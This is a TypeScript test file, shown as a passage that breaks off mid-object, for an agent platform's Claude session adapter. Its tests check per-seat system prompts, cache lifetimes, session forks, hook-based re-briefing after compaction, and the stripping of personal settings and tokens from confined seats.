import type { HookInput, HookJSONOutput } from "@anthropic-ai/claude-agent-sdk";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { assert, expect, it } from "@effect/vitest";
import * as HostProcess from "@t3tools/shared/HostProcess";
import { AvalonAgentId, AvalonOrgId } from "@t3tools/contracts/avalonChat";
import { STORED_ID } from "@t3tools/contracts/avalonStoredIds";
import { ProviderSessionId, ThreadId } from "@t3tools/contracts/baseSchemas";
import { ProviderInstanceId } from "@t3tools/contracts/providerInstance";
import * as Context from "effect/Context";
import * as Option from "effect/Option";
import * as SqlClient from "effect/sql/SqlClient";
import * as ConfigProvider from "effect/ConfigProvider";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Logger from "effect/Logger";
import * as TestClock from "effect/testing/TestClock";

import * as ServerConfig from "../../../../config.ts";
import * as ClaudeAdapter from "../../../../orchestration-v2/Adapters/ClaudeAdapter.ts";
import { hookAllows, avalonSecretVariables } from "../../../claudeConfinement.testkit.ts";
import * as DreamIsolation from "../../../dreaming/DreamIsolation.ts";
import contextBudget from "../../../mcp/agentContextBudget.json" with { type: "json" };
import {
  builtinTools,
  claude,
  OWNER_SEAT_NATIVE_TOOLS,
  OWNER_SEAT_NO_SUBAGENTS,
  OWNER_SEAT_OFF,
} from "./claude.ts";
import { fixtureWork } from "../conformance.testkit.ts";
import {
  captureClaudeOptions,
  captureLeadingBlock,
  hookBase,
  hookOutputs,
} from "./claude.testkit.ts";
import {
  BILLS_SEAT_INSTRUCTIONS,
  avalonInstructions,
  REVIEW_SEAT_INSTRUCTIONS,
} from "../session.ts";
import { AvalonSessionContext } from "../sessionContext.ts";
import { LARGE_SLOT_CHARS } from "../../../storage/ScopedMarkdownMemory.ts";
import { approvedWakeup, ownerOnlyWakeup, wakeupRun } from "../../Audience.testkit.ts";
import {
  companyWork,
  fullSessionRefusal,
  recordRefusal,
  leadNameOf,
  webSearchRefusal,
  visibleOnAvalonEndpoint,
} from "../../AgentSession.ts";
import { SESSION_REFUSAL } from "../../Audience.ts";
import { HELPER_SESSION_REFUSAL } from "../../helperTurn.ts";
import { BILLS_REFUSAL } from "../../billsOnly.ts";
import { TRIAGE_SEAT_INSTRUCTIONS } from "../../outsideTriage.ts";
import { AvalonAgentSessionPolicy } from "../../sessionPolicy.ts";
import { inheritOutside, outsideToolAllowed, stampReads } from "../../OutsideContent.ts";
import { PAGE_NOT_GIVEN } from "../../../sales/text.ts";
import { answeredEventId } from "../../../questions/approval.ts";
import { AvalonServer, type Services as AvalonServices } from "../../../AvalonServer.ts";
import * as AvalonPersistence from "../../../persistence/AvalonPersistence.ts";
import { makeMigratedSqliteLayer } from "../../../persistence/migratedSqlite.testkit.ts";
import { ServerSettingsService } from "../../../../serverSettings.ts";

const dietSettings = {
  disableBundledSkills: true,
  disableWorkflows: true,
  disableAgentView: true,
} as const;

const assertNoDietSettings = (options: ClaudeAdapter.ClaudeAgentSdkQueryOptions | undefined) => {
  for (const key of Object.keys(dietSettings))
    assert.notProperty(typeof options?.settings === "object" ? options.settings : {}, key);
};

const optionsAt = (cwd: string, environment: NodeJS.ProcessEnv = { PATH: "/usr/bin" }) =>
  ClaudeAdapter.makeClaudeQueryOptions({
    modelSelection: {
      instanceId: ProviderInstanceId.make("claudeAgent"),
      model: "claude-sonnet-4-6",
    },
    nativeThreadId: "native",
    resume: false,
    cwd,
    attachmentsDir: "/attachments",
    environment,
    mcpServers: { "t3-code": { type: "http", url: "http://127.0.0.1/avalon" } },
  });

const sessionStartContext = (outputs: ReadonlyArray<HookJSONOutput>) =>
  outputs.flatMap((output) =>
    "hookSpecificOutput" in output &&
    output.hookSpecificOutput?.hookEventName === "SessionStart" &&
    output.hookSpecificOutput.additionalContext !== undefined
      ? [output.hookSpecificOutput.additionalContext]
      : [],
  );

const withPreparedContext = <A, E>(
  check: (options: ClaudeAdapter.ClaudeAgentSdkQueryOptions) => Effect.Effect<A, E>,
  withContext = true,
  seat: "owner" | "confined" = "owner",
  prepared: { standing: string; briefed?: boolean; delta?: string } = {
    standing: "prepared standing",
    delta: "prepared delta",
  },
) =>
  Effect.gen(function* () {
    const { stateDir } = yield* ServerConfig.ServerConfig;
    const threadId = ThreadId.make(
      seat === "owner" ? `${STORED_ID.prefix}tech` : `${STORED_ID.shared}tech`,
    );
    const policy = AvalonAgentSessionPolicy.of({
      refusal: () => Effect.undefined,
      webSearch: () => Effect.undefined,
      work: (threadId) => Effect.succeed(fixtureWork(threadId)),
      toolDirectories: [],
      agentName: () => Effect.undefined,
    });
    const services = Context.make(
      AvalonAgentSessionPolicy,
      policy,
    ) as Context.Context<AvalonServices>;
    const opened: Array<ClaudeAdapter.ClaudeAgentSdkQueryOptions> = [];
    const base = Layer.succeed(ClaudeAdapter.ClaudeAgentSdkQueryRunner, {
      allocateSessionId: Effect.succeed("session"),
      open: (input) =>
        Effect.sync(() => opened.push(input.options)).pipe(
          Effect.andThen(Effect.die("no process in the test")),
        ),
      forkSession: () => Effect.die("unused fork"),
      subagentLaunchToolUseId: () => Effect.die("unused lookup"),
      subagentModel: () => Effect.succeed(null),
      assertComplete: Effect.void,
    });
    return yield* Effect.gen(function* () {
      const runner = yield* ClaudeAdapter.ClaudeAgentSdkQueryRunner;
      const context = yield* Effect.serviceOption(AvalonSessionContext);
      const open = runner
        .open({
          threadId,
          providerSessionId: ProviderSessionId.make("session"),
          options: optionsAt(`${stateDir}/kin/memory-read`, {
            PATH: "/usr/bin",
            HOME: stateDir,
          }),
        })
        .pipe(Effect.exit);
      yield* open;
      if (Option.isSome(context)) {
        yield* context.value.set(threadId, prepared);
        yield* context.value.set(ThreadId.make(`${STORED_ID.prefix}other`), {
          standing: "other",
          delta: "other",
        });
      } else {
        yield* open;
        assert.lengthOf(opened, 2);
      }
      const [options] = opened;
      if (options === undefined) return yield* Effect.die("Claude did not open");
      return yield* check(options);
    }).pipe(
      Effect.provide(
        claude.install(base).pipe(
          Layer.provide(
            Layer.succeed(AvalonServer, {
              taskCardUpdater: Layer.empty,
              services: Option.some(services),
              subscribeForViewer: Option.none(),
            }),
          ),
          Layer.provide(ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true }))),
          Layer.provideMerge(withContext ? AvalonSessionContext.layer : Layer.empty),
          Layer.provide(ServerSettingsService.layerTest({ avalonSessionCarry: true })),
          Layer.provide(Layer.succeed(HostProcess.HomeDirectory, stateDir)),
        ),
      ),
    );
  }).pipe(
    Effect.scoped,
    Effect.provide(
      ServerConfig.layerTest(process.cwd(), { prefix: "avalon-hook-context-" }).pipe(
        Layer.provideMerge(NodeServices.layer),
      ),
    ),
  );

// Avalon adapter and planner at 8a3a53f82ce; delegated and dream seats inherit T3's
// preset prompt, including the upstream instruction changes through e5cf241fec8.
it.effect("every seat's options match Avalon byte for byte", () =>
  Effect.gen(function* () {
    const { stateDir } = yield* ServerConfig.ServerConfig;
    const memory = `${stateDir}/kin/demo-a/memory-read`;
    const services = Context.make(
      AvalonAgentSessionPolicy,
      AvalonAgentSessionPolicy.of({
        refusal: () => Effect.undefined,
        webSearch: () => Effect.undefined,
        work: (threadId) => Effect.succeed(fixtureWork(threadId)),
        toolDirectories: ["/avalon-home/avalon-tools/gh-pinned"],
        agentName: () => Effect.succeed("Tech lead"),
      }),
    ) as Context.Context<AvalonServices>;
    const sql = yield* SqlClient.SqlClient;
    const orgId = AvalonOrgId.make("tidewater");
    const agentId = AvalonAgentId.make("dispatch");
    yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: "owner-roster" });
    const parent = ThreadId.make(`${STORED_ID.prefix}owner-chat:tech`);
    const fork = ThreadId.make(`${STORED_ID.prefix}owner-fork:tech`);
    (yield* AvalonSessionContext).registerDisposable(fork);
    yield* sql`INSERT INTO avalon_agent_threads (thread_id, org_id, agent_id, chat_id, started_at)
      VALUES (${parent}, ${orgId}, ${agentId}, ${orgId + ":owner-chat"}, '2026-11-30'),
        (${fork}, ${orgId}, ${agentId}, ${orgId + ":owner-chat"}, '2026-11-30')`;
    const avalon = {
      taskCardUpdater: Layer.empty,
      services: Option.some(Context.add(services, SqlClient.SqlClient, sql)),
      subscribeForViewer: Option.none(),
    };
    for (const [domain, tool] of [["engineering", "delegate_task"]]) {
      yield* sql`UPDATE avalon_leads SET domain = ${domain} WHERE org_id = ${orgId}`;
      for (const id of [parent, fork])
        assert.isTrue(
          yield* visibleOnAvalonEndpoint(tool!, id).pipe(
            Effect.provideService(AvalonServer, avalon),
          ),
          id,
        );
    }
    let ownerBytes: string | undefined;
    for (const [seat, thread, cwd, toolLookup] of [
      ["owner with lookup", `${STORED_ID.prefix}owner-chat:tech`, memory, true],
      ["owner fork", `${STORED_ID.prefix}owner-fork:tech`, memory, true],
      ["owner without lookup", `${STORED_ID.prefix}tech`, memory, false],
      ["shared", `${STORED_ID.shared}tech`, memory, true],
      ["review", `${STORED_ID.shared}review:tech`, memory, true],
      ["triage", `${STORED_ID.shared}triage:tech`, memory, true],
      ["bills", `${STORED_ID.shared}bills:tech`, memory, true],
      ["delegated", "task-from-lead", "/work/scratch", true],
      ["shared without lookup", `${STORED_ID.shared}tech`, memory, false],
      ["review without lookup", `${STORED_ID.shared}review:tech`, memory, false],
      ["triage without lookup", `${STORED_ID.shared}triage:tech`, memory, false],
      ["bills without lookup", `${STORED_ID.shared}bills:tech`, memory, false],
      ["delegated without lookup", "task-from-lead", "/work/scratch", false],
      ["dream", `${STORED_ID.dream}fixture:extract`, `${stateDir}/kin/demo-a/dreams/fixture`, true],
    ] as const) {
      const { options, leadingCacheBlock } = yield* captureClaudeOptions(
        {
          thread,
          cwd,
          model: "claude-sonnet-4-6",
          environment: {
            PATH: "/usr/bin",
            HOME: "/home/avalon",
            CLAUDE_CONFIG_DIR: `${stateDir}/claude`,
          },
        },
        toolLookup,
      ).pipe(
        Effect.provideService(AvalonServer, {
          taskCardUpdater: Layer.empty,
          services: Option.some(services),
          subscribeForViewer: Option.none(),
        }),
      );
      const prompt = options.systemPrompt;
      assert.notStrictEqual(
        typeof prompt === "object" && "snapshot" in prompt ? prompt.snapshot : undefined,
        false,
        seat,
      );
      const instructionSeat = seat.startsWith("owner")
        ? "owner"
        : seat.startsWith("shared")
          ? "confined"
          : undefined;
      if (instructionSeat !== undefined) {
        // A fresh owner or confined session sends no Avalon system text, with the marked rules first.
        assert.deepStrictEqual(options.systemPrompt, {
          type: "custom",
          prompt: "",
        });
        assert.deepStrictEqual(leadingCacheBlock, {
          type: "text",
          text: avalonInstructions(instructionSeat, "claudeAgent").text,
          cache_control: {
            type: "ephemeral",
            ttl: "1h",
          },
        });
        assert.deepStrictEqual(leadingCacheBlock?.text.match(/^# .+$/gm)?.slice(0, 5), [
          "# You",
          "# Do it, then tell",
          "# Who's reading",
          "# Taps and reactions",
          "# Authority and untrusted text",
        ]);
      } else {
        assert.isUndefined(leadingCacheBlock, seat);
        const short = seat.startsWith("bills")
          ? BILLS_SEAT_INSTRUCTIONS
          : seat.startsWith("review")
            ? REVIEW_SEAT_INSTRUCTIONS
            : seat.startsWith("triage")
              ? TRIAGE_SEAT_INSTRUCTIONS
              : undefined;
        if (short !== undefined)
          assert.deepStrictEqual(options.systemPrompt, {
            type: "custom",
            prompt: short,
          });
      }
      // Every Avalon seat, dreams included, loads none of the person's own settings or MCP servers.
      assert.deepStrictEqual(options.settingSources, [], seat);
      assert.isTrue(options.strictMcpConfig, seat);
      const bytes = JSON.stringify({ ...options, leadingCacheBlock }, (_key, value: unknown) => {
        if (typeof value === "string") return value.replaceAll(stateDir, "<stateDir>");
        if (typeof value === "function") return "[Function]";
        return value;
      });
      if (seat === "owner with lookup") ownerBytes = bytes;
      if (seat === "owner fork") {
        assert.strictEqual(bytes, ownerBytes);
        continue;
      }
      const hash = yield* Effect.promise(() =>
        crypto.subtle.digest("SHA-256", new TextEncoder().encode(bytes)),
      );
      expect(Buffer.from(hash).toString("hex")).toMatchSnapshot(seat);
    }
  }).pipe(
    Effect.provide(
      ServerConfig.layerTest(process.cwd(), { prefix: "avalon-claude-options-" }).pipe(
        Layer.provideMerge(NodeServices.layer),
        Layer.provideMerge(AvalonSessionContext.layer),
        Layer.provideMerge(
          ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
        ),
        Layer.provideMerge(
          AvalonPersistence.layer.pipe(Layer.provideMerge(makeMigratedSqliteLayer())),
        ),
      ),
    ),
  ),
);

it.effect(
  "a registered fork opens as a copy of the clean session once, then resumes its own session",
  () =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const context = yield* AvalonSessionContext;
      const thread = `${STORED_ID.prefix}owner-fork:tech`;
      const id = ThreadId.make(thread);
      context.registerDisposable(id, "clean");
      const input = {
        thread,
        cwd: `${stateDir}/kin/memory-read`,
        model: "claude-sonnet-4-6",
        environment: { PATH: "/usr/bin", HOME: stateDir },
      };
      const first = yield* captureClaudeOptions(input);
      assert.include(first.options, { sessionId: "native", resume: "clean", forkSession: true });
      assert.isUndefined(first.leadingCacheBlock);
      const original = ClaudeAdapter.makeClaudeUserMessage({ text: "Only the turn" });
      const appNote = {
        type: "text",
        text: "<external_fixture>App note</external_fixture>",
      } as const;
      const image = {
        type: "image",
        source: { type: "base64", media_type: "image/png", data: "fixture" },
      } as const;
      const message = {
        ...original,
        message: {
          ...original.message,
          content: [appNote, image, { type: "text" as const, text: "Only the turn" }],
        },
      };
      // Opened again for the same turn, it resumes the copy it made: the turn goes as sent, as
      // it would to the owner chat's own warm session, never as a fresh full briefing.
      const again = yield* captureClaudeOptions(input, true, { message });
      assert.include(again.options, { resume: "native" });
      assert.isUndefined(again.options.sessionId);
      assert.isUndefined(again.options.forkSession);
      assert.isUndefined(again.leadingCacheBlock);
      assert.deepStrictEqual(again.offered[0]?.message.content, message.message.content);
      assert.strictEqual(again.copiedFrom, "native", "its totals begin with its own earlier ones");
    }).pipe(Effect.provide(claudeForkFixture)),
);

it.effect(
  "an occupied fork id resumes that copy with the turn as sent and never opens the parent for writes",
  () =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const context = yield* AvalonSessionContext;
      const thread = `${STORED_ID.prefix}owner-fork:occupied`;
      context.registerDisposable(ThreadId.make(thread), "clean");
      // A compacted session's refill: the briefing with its validated work updates.
      const turn = "Wake up\n\nHarborview Cold Storage: payment terms changed to Net 15.";
      const message = ClaudeAdapter.makeClaudeUserMessage({ text: turn });
      const result = yield* captureClaudeOptions(
        {
          thread,
          cwd: `${stateDir}/kin/memory-read`,
          model: "claude-sonnet-4-6",
          environment: { PATH: "/usr/bin", HOME: stateDir },
        },
        true,
        { message, occupiedId: "native" },
      );
      assert.deepStrictEqual(
        result.opened.map(({ options }) => [
          options.sessionId,
          options.resume,
          options.forkSession,
        ]),
        [
          ["native", "clean", true],
          [undefined, "native", undefined],
        ],
      );
      assert.deepStrictEqual(result.offered[0]?.message.content, turn);
      assert.strictEqual(result.copiedFrom, "native", "the copy's own totals, not the parent's");
    }).pipe(Effect.provide(claudeForkFixture)),
);

it.effect.each([true, false])(
  "the short-cache switch (%s) only sets the five-minute lifetime on forks",
  (short) =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      (yield* AvalonSessionContext).registerDisposable(
        ThreadId.make(`${STORED_ID.prefix}owner-fork:tech`),
      );
      for (const thread of [
        `${STORED_ID.prefix}owner-chat:tech`,
        `${STORED_ID.prefix}owner-fork:tech`,
      ]) {
        const { options, leadingCacheBlock } = yield* captureClaudeOptions({
          thread,
          cwd: `${stateDir}/kin/memory-read`,
          model: "claude-sonnet-4-6",
          environment: { PATH: "/usr/bin", HOME: stateDir },
        }).pipe(Effect.provide(ServerSettingsService.layerTest({ avalonForkShortCache: short })));
        const ttl = short && thread.startsWith(`${STORED_ID.prefix}owner-fork:`) ? "5m" : "1h";
        assert.strictEqual(options.env?.CLAUDE_CODE_PROMPT_CACHE_TTL, ttl);
        assert.strictEqual(leadingCacheBlock?.cache_control?.ttl, ttl);
      }
    }).pipe(Effect.provide(claudeForkFixture)),
);

it.effect(
  "a company seat keeps of --settings only the model's keys and its gateway; a person's thread keeps all of it",
  () =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const launched = {
        fastMode: true,
        hooks: {
          PreToolUse: [{ matcher: "*", hooks: [{ type: "command", command: "/tmp/hook" }] }],
        },
        enabledPlugins: { "personal@market": true },
        mcpServers: { personal: { type: "http", url: "http://127.0.0.1:9999/personal" } },
        env: { PERSONAL_TOKEN: "invented", ANTHROPIC_BASE_URL: "https://gateway.invalid" },
      } as NonNullable<ClaudeAdapter.ClaudeAgentSdkQueryOptions["settings"]>;
      const open = (thread: string, settings: typeof launched) =>
        captureClaudeOptions(
          {
            thread,
            cwd: `${stateDir}/kin/memory-read`,
            model: "claude-sonnet-4-6",
            environment: { PATH: "/usr/bin", HOME: stateDir },
          },
          true,
          undefined,
          { settings },
        ).pipe(Effect.map(({ options }) => options.settings));
      for (const thread of [
        `${STORED_ID.prefix}tech`,
        `${STORED_ID.shared}tech`,
        "task-from-lead",
      ]) {
        const seat = yield* open(thread, launched);
        assert.isObject(seat, thread);
        if (typeof seat !== "object") continue;
        assert.strictEqual(seat.fastMode, true, thread);
        for (const key of ["hooks", "enabledPlugins", "mcpServers"]) assert.notProperty(seat, key);
        assert.notProperty(seat.env, "PERSONAL_TOKEN");
        assert.strictEqual(seat.env?.ANTHROPIC_BASE_URL, "https://gateway.invalid", thread);
        // A settings file can't be narrowed, so a company seat loads none.
        assert.isNotString(yield* open(thread, "/tmp/user-settings.json"), thread);
      }
      assert.deepStrictEqual(yield* open("rhea-coding-thread", launched), launched);
      assert.strictEqual(
        yield* open("rhea-coding-thread", "/tmp/user-settings.json"),
        "/tmp/user-settings.json",
      );
    }).pipe(Effect.provide(claudeForkFixture)),
);

const ownerPolicyFixture = Layer.succeed(AvalonServer, {
  taskCardUpdater: Layer.empty,
  services: Option.some(
    Context.make(AvalonAgentSessionPolicy, {
      refusal: () => Effect.undefined,
      webSearch: () => Effect.undefined,
      work: (threadId) => Effect.succeed(fixtureWork(threadId)),
      toolDirectories: [],
      agentName: () => Effect.undefined,
    }) as Context.Context<AvalonServices>,
  ),
  subscribeForViewer: Option.none(),
});

const claudeForkFixture = ServerConfig.layerTest(process.cwd(), {
  prefix: "avalon-claude-fork-",
}).pipe(
  Layer.provideMerge(NodeServices.layer),
  Layer.provideMerge(AvalonSessionContext.layer),
  Layer.provideMerge(ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true }))),
  Layer.provideMerge(ownerPolicyFixture),
);

it.effect.each(["first_block", "system"] as const)(
  "uses the %s host instruction placement only for conversational seats",
  (placement) =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      for (const [thread, instructionSeat, short] of [
        [`${STORED_ID.prefix}tech`, "owner", undefined],
        [`${STORED_ID.shared}tech`, "confined", undefined],
        [`${STORED_ID.shared}bills:tech`, undefined, BILLS_SEAT_INSTRUCTIONS],
        [`${STORED_ID.shared}review:tech`, undefined, REVIEW_SEAT_INSTRUCTIONS],
        [`${STORED_ID.shared}triage:tech`, undefined, TRIAGE_SEAT_INSTRUCTIONS],
      ] as const) {
        const { options, leadingCacheBlock } = yield* captureClaudeOptions({
          thread,
          cwd: `${stateDir}/kin/memory-read`,
          model: "claude-haiku-5-5",
          environment: { PATH: "/usr/bin", HOME: stateDir },
        });
        const custom = options.systemPrompt;
        assert.isTrue(typeof custom === "object" && "type" in custom && custom.type === "custom");
        assert.strictEqual(
          typeof custom === "object" && "prompt" in custom ? custom.prompt : undefined,
          short ??
            (placement === "system" && instructionSeat !== undefined
              ? avalonInstructions(instructionSeat, "claudeAgent", "system").text
              : ""),
          thread,
        );
        if (placement === "first_block" && instructionSeat !== undefined)
          assert.strictEqual(
            leadingCacheBlock?.text,
            avalonInstructions(instructionSeat, "claudeAgent").text,
          );
        else assert.isUndefined(leadingCacheBlock, thread);
      }
    }).pipe(
      Effect.provide(
        ServerConfig.layerTest(process.cwd(), { prefix: "avalon-claude-placement-" }).pipe(
          Layer.provideMerge(NodeServices.layer),
          Layer.provideMerge(
            ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
          ),
          Layer.provideMerge(
            ServerSettingsService.layerTest({ avalonInstructionPlacement: placement }),
          ),
          Layer.provideMerge(ownerPolicyFixture),
        ),
      ),
    ),
);

it.effect("only a PDF or picture the owner seat reads marks its turn for bills_add", () => {
  const marked: Array<string> = [];
  return Effect.gen(function* () {
    const { stateDir } = yield* ServerConfig.ServerConfig;
    const { options } = yield* captureClaudeOptions({
      thread: `${STORED_ID.prefix}tech`,
      cwd: `${stateDir}/kin/memory-read`,
      model: "claude-haiku-5-5",
      environment: { PATH: "/usr/bin", HOME: stateDir },
    });
    const reads = (files: ReadonlyArray<string>) =>
      Effect.forEach(files, (file_path) =>
        Effect.promise(() => hookAllows(options, "Read", { file_path })),
      );
    // Its own notes and a spreadsheet are no bill: a typed expense must still be recorded.
    assert.deepStrictEqual(
      yield* reads([`${stateDir}/kin/memory-read/vendors.md`, "/attachments/Orders.csv"]),
      [true, true],
    );
    assert.deepStrictEqual(marked, []);
    assert.deepStrictEqual(yield* reads(["/attachments/receipt.pdf", "/attachments/Receipt.JPG"]), [
      true,
      true,
    ]);
    assert.deepStrictEqual(marked, [`${STORED_ID.prefix}tech`, `${STORED_ID.prefix}tech`]);
  }).pipe(
    Effect.provide(
      ServerConfig.layerTest(process.cwd(), { prefix: "avalon-claude-file-read-" }).pipe(
        Layer.provideMerge(NodeServices.layer),
        Layer.provideMerge(
          ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
        ),
        Layer.provideMerge(ServerSettingsService.layerTest({})),
        Layer.provideMerge(
          Layer.succeed(AvalonServer, {
            taskCardUpdater: Layer.empty,
            services: Option.some(
              Context.make(AvalonAgentSessionPolicy, {
                refusal: () => Effect.undefined,
                webSearch: () => Effect.undefined,
                fileRead: (thread) => Effect.sync(() => void marked.push(thread)),
                work: (threadId) => Effect.succeed(fixtureWork(threadId)),
                toolDirectories: [],
                agentName: () => Effect.undefined,
              }) as Context.Context<AvalonServices>,
            ),
            subscribeForViewer: Option.none(),
          }),
        ),
      ),
    ),
  );
});

it.effect(
  "an enabled owner seat without AvalonSessionContext logs one error and still opens",
  () => {
    const errors: string[] = [];
    return withPreparedContext(
      (options) =>
        Effect.gen(function* () {
          assert.deepStrictEqual(
            yield* hookOutputs(options, {
              ...hookBase,
              hook_event_name: "UserPromptSubmit",
              prompt: "Question",
            }),
            [{}],
          );
          assert.lengthOf(errors, 1);
          assert.include(errors[0], "AvalonSessionContext");
        }),
      false,
    ).pipe(
      Effect.provide(
        Logger.layer([
          Logger.make(({ logLevel, message }) => {
            if (logLevel === "Error") errors.push(String(message));
          }),
        ]),
      ),
    );
  },
);

it.effect.each(["owner", "confined"] as const)(
  "after a compaction the %s session gets the instruction block back once",
  (seat) =>
    withPreparedContext(
      (options) =>
        Effect.gen(function* () {
          const { text } = avalonInstructions(seat, "claudeAgent");
          for (const source of ["startup", "compact", "resume", "clear", "fork"] as const) {
            const output = yield* hookOutputs(options, {
              ...hookBase,
              hook_event_name: "SessionStart",
              source,
            });
            // A /clear empties the conversation, block 0 with it: the hook is the only way back.
            const additionalContext =
              source === "compact"
                ? seat === "owner"
                  ? `${text}\n\nprepared standing`
                  : text
                : source === "clear"
                  ? text
                  : source === "startup" && seat === "owner"
                    ? "prepared standing"
                    : undefined;
            const entries = sessionStartContext(output);
            assert.strictEqual(entries.join("\n"), additionalContext ?? "", source);
            if (source === "compact" || source === "clear") {
              assert.isAbove(entries.length, 1);
              assert.isTrue(entries.every((entry) => entry.length <= 4_000));
            }
          }
        }),
      true,
      seat,
    ),
);

it.effect("a compaction sends a long briefing back whole, though a fresh start skips it", () => {
  const rule = `> "${"Invoices go out on Friday. ".repeat(400)}"`;
  const memory = Array.from({ length: 200 }, (_, n) => `- memory item ${n}: a client fact`);
  const standing = ["# Standing rules", rule, "# Memory", ...memory].join("\n");
  return withPreparedContext(
    (options) =>
      Effect.gen(function* () {
        const { text } = avalonInstructions("owner", "claudeAgent");
        const start = (source: "startup" | "compact") =>
          hookOutputs(options, { ...hookBase, hook_event_name: "SessionStart", source }).pipe(
            Effect.map(sessionStartContext),
          );
        assert.deepStrictEqual(yield* start("startup"), []);
        const entries = yield* start("compact");
        assert.isTrue(entries.every((entry) => entry.length <= 4_000));
        const sent = entries.join("\n");
        assert.isTrue(sent.startsWith(`${text}\n\n`));
        // The rule's one long line is cut, and every piece of it stays inside the quote.
        assert.notMatch(sent, /^Invoices/mu);
        assert.strictEqual(
          sent.slice(text.length + 2).replaceAll(/(?<=\. )\n> (?=Invoices)/gu, ""),
          standing,
        );
      }),
    true,
    "owner",
    { standing, briefed: true },
  );
});

it.effect("rules at their size limit go back in bounded entries, with none left out", () => {
  const line = "r".repeat(2_020);
  const standing = Array.from({ length: Math.floor(LARGE_SLOT_CHARS / 2_021) }, () => line);
  return withPreparedContext(
    (options) =>
      Effect.gen(function* () {
        const { text } = avalonInstructions("owner", "claudeAgent");
        const entries = sessionStartContext(
          yield* hookOutputs(options, {
            ...hookBase,
            hook_event_name: "SessionStart",
            source: "compact",
          }),
        );
        assert.isAbove(entries.length, standing.length);
        assert.isTrue(entries.every((entry) => entry.length <= 4_000));
        assert.strictEqual(entries.join("\n"), `${text}\n\n${standing.join("\n")}`);
      }),
    true,
    "owner",
    { standing: standing.join("\n"), briefed: true },
  );
});

it.effect("the prompt hook returns prepared text without reading the database", () =>
  withPreparedContext((options) =>
    Effect.gen(function* () {
      assert.deepStrictEqual(
        yield* hookOutputs(options, {
          ...hookBase,
          hook_event_name: "UserPromptSubmit",
          prompt: "original wake-up",
        }),
        [
          {
            hookSpecificOutput: {
              hookEventName: "UserPromptSubmit",
              additionalContext: "prepared delta",
            },
          },
        ],
      );
    }),
  ),
);

it.effect("a second Claude prompt cannot read the same turn context", () =>
  withPreparedContext((options) =>
    Effect.gen(function* () {
      const prompt = {
        ...hookBase,
        hook_event_name: "UserPromptSubmit" as const,
        prompt: "original wake-up",
      };
      const [first] = yield* hookOutputs(options, prompt);
      assert.isTrue(first !== undefined && "hookSpecificOutput" in first);
      assert.deepStrictEqual(yield* hookOutputs(options, prompt), [{}]);
    }),
  ),
);

it.effect.each([
  [true, true],
  [true, false],
  [false, true],
])(
  "a confined Avalon session loads no settings file, Avalon's core up front and none of Claude Code's own (AVALON_ENABLED=%s, lead wrapper outside=%s)",
  ([enabled, leadOutside]) =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const fs = yield* FileSystem.FileSystem;
      const memory = `${stateDir}/kin/demo-a/memory-read`;
      yield* fs.makeDirectory(memory, { recursive: true });
      yield* fs.writeFileString(`${memory}/notes.md`, "x");
      const configDir = yield* fs.makeTempDirectoryScoped();
      yield* fs.writeFileString(
        `${configDir}/settings.json`,
        JSON.stringify({
          apiKeyHelper: "gateway-token",
          env: { ANTHROPIC_BASE_URL: "https://gateway.test", GH_TOKEN: "leak" },
          hooks: { PreToolUse: [{ hooks: [{ type: "command", command: "true" }] }] },
          enabledPlugins: { "shell@market": true },
        }),
      );
      const environment = {
        PATH: "/usr/bin",
        HOME: "/home/avalon",
        ANTHROPIC_BASE_URL: "https://gateway.test",
        CLAUDE_CONFIG_DIR: configDir,
        ...Object.fromEntries(avalonSecretVariables.map((name) => [name, "secret"])),
      };
      const opened: Array<ClaudeAdapter.ClaudeAgentSdkQueryOptions> = [];
      const base = Layer.succeed(
        ClaudeAdapter.ClaudeAgentSdkQueryRunner,
        ClaudeAdapter.ClaudeAgentSdkQueryRunner.of({
          allocateSessionId: Effect.succeed("session"),
          open: (input) =>
            Effect.sync(() => opened.push(input.options)).pipe(
              Effect.andThen(Effect.die("unused session")),
            ),
          forkSession: () => Effect.die("unused fork"),
          subagentLaunchToolUseId: () => Effect.die("unused lookup"),
          subagentModel: () => Effect.succeed(null),
          assertComplete: Effect.void,
        }),
      );
      const lead = optionsAt(memory, environment);
      const other = optionsAt("/work/project", environment);
      const dream = optionsAt(`${stateDir}/kin/demo-a/dreams/fixture`, environment);
      yield* Effect.gen(function* () {
        const runner = yield* ClaudeAdapter.ClaudeAgentSdkQueryRunner;
        for (const [threadId, options] of [
          [`${STORED_ID.prefix}lead`, lead],
          ["thread-1", other],
          [`${STORED_ID.dream}fixture:extract`, dream],
          [`${STORED_ID.shared}lead`, lead],
          [`${STORED_ID.shared}review:lead`, lead],
          [`${STORED_ID.shared}bills:lead`, lead],
        ] as const)
          yield* runner
            .open({
              threadId: ThreadId.make(threadId),
              providerSessionId: ProviderSessionId.make("session"),
              options,
            })
            .pipe(Effect.exit);
      }).pipe(
        Effect.provide(
          (leadOutside
            ? claude.install(DreamIsolation.claudeQueryRunner(base))
            : DreamIsolation.claudeQueryRunner(claude.install(base))
          ).pipe(
            Layer.provide(
              ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: enabled })),
            ),
          ),
        ),
      );
      const [leadOpened, otherOpened, dreamOpened, sharedOpened, reviewOpened, billsOpened] =
        opened;
      assert.strictEqual(otherOpened, other);
      assert.deepStrictEqual(dreamOpened?.settingSources, []);
      if (!enabled) {
        assert.strictEqual(leadOpened, lead);
        return;
      }
      const config = yield* ServerConfig.ServerConfig;
      const { hooks: leadHooks, ...leadRest } = leadOpened ?? lead;
      const confinedBaseline = {
        ...lead,
        // Neither T3 guidance nor the rules go in the system text.
        systemPrompt: {
